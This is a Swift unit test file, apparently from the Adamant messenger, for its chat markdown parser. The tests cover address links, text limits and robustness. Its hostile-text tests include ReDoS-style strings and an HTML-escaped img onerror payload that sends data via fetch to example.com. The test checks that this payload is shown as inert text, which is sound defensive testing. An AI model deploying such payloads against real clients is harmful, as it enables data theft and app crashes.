//
//  MessageRenderingTests.swift
//  AdamantTests
//
//  Copyright © 2026 Adamant. All rights reserved.
//

import CommonKit
import MarkdownKit
import XCTest

@testable import Adamant

final class MessageRenderingTests: XCTestCase {
    private var parser: MarkdownParser { ChatMessageFactory.markdownParser }

    private var allParsers: [MarkdownParser] {
        [ChatMessageFactory.markdownParser, ChatMessageFactory.markdownReplyParser, .forMessages()]
    }

    // MARK: ADM links

    func test_simpleAddress_isLink() {
        let result = parser.parseMessage("Write to U3716604363012166999, please")

        XCTAssertEqual(result.string, "Write to U3716604363012166999, please")
        XCTAssertEqual(link(in: result, at: "U3716604363012166999"), "adm:U3716604363012166999")
    }

    func test_advancedAddress_showsLabelAndAddress() {
        let result = parser.parseMessage(
            "😀 [Джону Doe](adm:U9821606738809290000?label=John+Doe&message=Just+say+hello) 👍"
        )

        XCTAssertEqual(result.string, "😀 Джону Doe:U9821606738809290000 👍")
        XCTAssertEqual(
            link(in: result, at: "Джону Doe:U9821606738809290000"),
            "adm:U9821606738809290000?label=John+Doe&message=Just+say+hello"
        )
        XCTAssertNil(link(in: result, at: "👍"))
    }

    func test_advancedAddress_withoutLabel_showsAddress() {
        let result = parser.parseMessage("[](adm:U9821606738809290000)")

        XCTAssertEqual(result.string, "U9821606738809290000")
        XCTAssertEqual(link(in: result, at: "U9821606738809290000"), "adm:U9821606738809290000")
    }

    func test_twoAdvancedAddresses_areSeparateLinks() {
        let result = parser.parseMessage("[A](adm:U9821606738809290000)[B](adm:U3716604363012166999)")

        XCTAssertEqual(result.string, "A:U9821606738809290000B:U3716604363012166999")
        XCTAssertEqual(link(in: result, at: "A:U"), "adm:U9821606738809290000")
        XCTAssertEqual(link(in: result, at: "B:U"), "adm:U3716604363012166999")
    }

    func test_webAddress_isReplacedWithAdmAddress() {
        let result = parser.parseMessage(
            "See https://msg.adamant.im?address=U9821606738809290000&label=John+Doe."
        )

        XCTAssertEqual(result.string, "See U9821606738809290000.")
        XCTAssertEqual(
            link(in: result, at: "U9821606738809290000"),
            "adm:U9821606738809290000?label=John%20Doe"
        )
    }

    // MARK: Hostile texts

    func test_hostileTexts_areParsedQuickly() {
        let texts = [
            // The old expression doubled the search time with every fragment
            "https://a" + String(repeating: "?address=U1234567x", count: 200) + "((",
            String(repeating: "https://a.b?address=U1234567 ", count: 700),
            String(repeating: "[", count: 20_000),
            String(repeating: "[a](adm:", count: 2_500),
            String(repeating: "`", count: 19_999),
            String(repeating: "`a``", count: 5_000),
            String(repeating: "a.", count: 10_000),
            String(repeating: "**a _b ", count: 2_800),
            String(repeating: "\\a", count: 10_000),
            String(repeating: "<(`https://", count: 1_800),
            String(repeating: "#", count: 20_000)
        ]

        for text in texts {
            for text in [text, String(text.prefix(MessageDisplayLimits.formattedLength))] {
                let start = Date()
                _ = parser.parseMessage(text)
                _ = ChatMessageFactory.markdownReplyParser.parsePreview(text)
                XCTAssertLessThan(Date().timeIntervalSince(start), 2, String(text.prefix(20)))
            }
        }
    }

    /// On September 6, 2026 such a message was sent to thousands of accounts. Version 3.10.1 crashed on "[String(a)"
    /// every time when chats were loaded, so it was not possible to open the app.
    func test_messageWithScript_isShownAsText() {
        let texts = [
            "[a)",
            "[String(a)",
            "&lt;img src=x onerror=&quot;(async()=>{try{var rows=(out||[]).map(function(r){return[String(r.name),"
                + "Array.from(r.value)]});fetch('https://example.com?a=U3716604363012166999&d='+rows)}catch(e){}})();&quot;&gt;"
        ]

        for text in texts {
            for parser in allParsers {
                XCTAssertEqual(parser.parseMessage(text).string, text)
                XCTAssertEqual(parser.parsePreview(text).string, text)
            }

            XCTAssertEqual(text.withoutMarkdown, text)
        }
    }

    func test_randomMarkdown_doesNotCrash() {
        let parts = [
            "[", "]", "(", ")", "*", "**", "_", "__", "~~", "`", "```", "#", ">", "- ", "\\", "\n", " ", "a", "1234", "00d8",
            "😀", "e\u{301}", "\u{0}", "\u{202E}", "adm:", "U3716604363012166999", "https://", "a.im/", "?address=", "&label=", "%", "📄2"
        ]

        // The same texts in every run
        var state: UInt64 = 2026
        let random: (Int) -> Int = { limit in
            state = state &* 6_364_136_223_846_793_005 &+ 1_442_695_040_888_963_407
            return Int((state >> 33) % UInt64(limit))
        }

        for _ in 0..<3_000 {
            let text = (0...random(25)).map { _ in parts[random(parts.count)] }.joined()
            allParsers.forEach { _ = $0.parseMessage(text) }
        }
    }

    func test_plainText_hasNoMarkdown() {
        XCTAssertEqual("**Hi**, [site](https://adamant.im/a_(b)) `code`".withoutMarkdown, "Hi, site code")
    }

    func test_longText_isShownWithoutFormatting() {
        let text = "**bold** " + String(repeating: "a", count: MessageDisplayLimits.formattedLength)
        XCTAssertEqual(parser.parseMessage(text).string, text)
    }

    func test_preview_isLimited() {
        let text = String(repeating: "a", count: 1_000)
        XCTAssertEqual(parser.parsePreview(text).length, MessageDisplayLimits.previewLength + 1)
    }

    // MARK: Limits

    func test_limited_countsLinesAndScalars() {
        XCTAssertEqual("abc".limited(length: 3), "abc")
        XCTAssertEqual("abcd".limited(length: 3), "abc…")
        XCTAssertEqual("a\nb\nc".limited(length: 10, lines: 2), "a\nb…")
        XCTAssertEqual("".limited(length: 0), "")

        let combining = "e" + String(repeating: "\u{301}", count: 1_000)
        XCTAssertEqual(combining.limited(length: 10).unicodeScalars.count, 11)
    }

    private func link(in text: NSAttributedString, at substring: String) -> String? {
        let range = (text.string as NSString).range(of: substring)
        guard range.location != NSNotFound else { return nil }

        var linkRange = NSRange()
        let url =
            text.attribute(
                .link,
                at: range.location,
                longestEffectiveRange: &linkRange,
                in: NSRange(location: .zero, length: text.length)
            ) as? URL

        return url?.absoluteString
    }
}
